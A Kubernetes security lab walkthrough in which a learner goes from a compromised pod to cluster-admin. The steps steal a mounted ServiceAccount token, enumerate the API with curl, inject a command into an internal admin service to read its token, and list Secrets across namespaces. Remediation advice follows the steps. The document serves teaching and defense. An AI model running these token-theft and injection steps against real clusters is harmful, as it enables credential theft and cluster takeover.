# Writeup 02 - ServiceAccount Enumeration and Privilege Escalation

## Goal

In this lab, you will use a compromised pod to communicate with the Kubernetes API. First, you will enumerate resources with the pod's own ServiceAccount. Then, you will move laterally to an internal admin pod that uses a more privileged ServiceAccount.

The goal is to understand:

- that pods often have a Kubernetes identity
- how ServiceAccount tokens are used against the Kubernetes API
- how RBAC controls what a pod is allowed to do
- how the absence of NetworkPolicy can allow free pod-to-pod communication
- how an overprivileged ServiceAccount can lead to privilege escalation

## Prerequisites

All resources should be deployed:

```bash
kubectl get pods,svc,serviceaccount -n workshop
```

You should see both `vulnerable-web` and `internal-admin`.

## Step 1 - Exec into the compromised pod

Get the pod name:

```bash
kubectl get pods -n workshop
```

Exec into `vulnerable-web`:

```bash
kubectl exec -it -n workshop <vulnerable-web-pod> -- /bin/sh
```

## Step 2 - Find the ServiceAccount files

Inside the pod:

```bash
ls -la /var/run/secrets/kubernetes.io/serviceaccount/
```

You should see files such as:

```text
ca.crt
namespace
token
```

Kubernetes automatically mounts the pod's ServiceAccount token. This token represents the pod's identity when talking to the Kubernetes API.

Read the namespace:

```bash
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
```

Store the token and API server URL:

```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)
APISERVER=https://kubernetes.default.svc
```

## Step 3 - Query the Kubernetes API

Try to list pods in the same namespace:

```bash
curl -k -H "Authorization: Bearer $TOKEN" \
  $APISERVER/api/v1/namespaces/$NS/pods
```

You should get JSON back from the Kubernetes API. This confirms that the pod's ServiceAccount can communicate with the API server.

## Step 4 - Enumerate services

List services:

```bash
curl -k -H "Authorization: Bearer $TOKEN" \
  $APISERVER/api/v1/namespaces/$NS/services
```

Look for the service:

```text
internal-admin
```

It is only a `ClusterIP` service, which means it is not directly exposed outside the cluster. However, other pods inside the cluster can normally reach it.

## Step 5 - Test pod-to-pod communication

From the shell in `vulnerable-web`:

```bash
curl http://internal-admin
```

You should receive HTML from the same vulnerable web application.

This works because there is no NetworkPolicy blocking traffic between pods in the `workshop` namespace. In many Kubernetes clusters, pod-to-pod traffic is allowed by default.

## Step 6 - Exploit command injection in internal-admin

Send a command to `internal-admin` through its web form:

```bash
curl -s -X POST \
  -d 'cmd=whoami' \
  http://internal-admin
```

You should see `root` in the HTML response.

Retrieve the admin pod's ServiceAccount token:

```bash
curl -s -X POST \
  -d 'cmd=cat /var/run/secrets/kubernetes.io/serviceaccount/token' \
  http://internal-admin
```

Copy the token value from the HTML response. This is the token for `admin-sa`, not `workshop-sa`.

Store it in a variable:

```bash
ADMIN_TOKEN='<paste-token-here>'
```

## Step 7 - Confirm privilege escalation

Try to list namespaces with the new token:

```bash
curl -k -H "Authorization: Bearer $ADMIN_TOKEN" \
  $APISERVER/api/v1/namespaces
```

If you get back a list of namespaces, you now have higher privileges than before.

Try to list Secrets across all namespaces:

```bash
curl -k -H "Authorization: Bearer $ADMIN_TOKEN" \
  $APISERVER/api/v1/secrets
```

This works because `internal-admin` uses `admin-sa`, and `admin-sa` is bound to `cluster-admin`.

## Why does this work?

The first pod uses `workshop-sa`. It has limited, but still dangerous, permissions:

```yaml
resources:
  - pods
  - services
  - endpoints
  - configmaps
  - secrets
verbs:
  - get
  - list
  - watch
```

That is enough to enumerate resources and discover `internal-admin`.

The internal admin pod uses:

```yaml
serviceAccountName: admin-sa
```

And `admin-sa` has an intentionally dangerous binding:

```yaml
kind: ClusterRoleBinding
roleRef:
  kind: ClusterRole
  name: cluster-admin
```

When you exploit command injection in `internal-admin`, you can read its ServiceAccount token. That token has cluster-admin privileges.

## Important note about the default ServiceAccount

A `default` ServiceAccount is not cluster-admin by default. Normally, it has very limited permissions. The privilege escalation in this lab works because we intentionally created an overprivileged `admin-sa` and placed it on an internal pod.

## What did we learn?

- Pods often have ServiceAccount tokens mounted automatically.
- RBAC controls what the token is allowed to do.
- Read permissions can be dangerous because they help an attacker enumerate the cluster.
- Without NetworkPolicy, a compromised pod can often reach internal services.
- An overprivileged ServiceAccount on the wrong pod can become a privilege escalation path.

## Remediation

- Do not give pods more RBAC permissions than they need.
- Avoid `cluster-admin` for application pods.
- Set `automountServiceAccountToken: false` on pods that do not need the Kubernetes API.
- Use NetworkPolicies to restrict pod-to-pod traffic.
- Separate internal admin functionality from regular workloads.
- Remove command injection vulnerabilities from all applications, not only internet-facing ones.

## Other paths an attacker might investigate

The `internal-admin` path is only one possible route after compromising a pod.In a real cluster, an attacker would usually enumerate broadly and look for several possible next steps.

They might read Kubernetes Secrets if their ServiceAccount has permission. Secrets can contain database passwords, API keys, registry credentials, cloud credentials, or application tokens. This is why read access to Secrets is high impact.

They might inspect ConfigMaps. ConfigMaps should not contain sensitive data, but they often reveal useful information such as internal URLs, database hostnames, feature flags, environment names, or references to Secret names.

They might enumerate Services and Endpoints to discover internal systems that are not exposed outside the cluster. A `ClusterIP` service is internal, but it is often reachable from other pods unless NetworkPolicies block the traffic.

They might look for interesting ServiceAccounts by inspecting pods and deployments. Names like `admin`, `backup`, `deployer`, `runner`, `operator`, or `debug` can indicate workloads worth investigating.

If RBAC allows write access to workloads, the impact can be much higher. An attacker may be able to create pods, patch deployments, mount Secrets, use dangerous `hostPath` volumes, or run containers with weaker security settings.

In cloud environments, the attacker may also look for cloud credentials or workload identity tokens. A Kubernetes compromise can sometimes become a cloud account compromise.
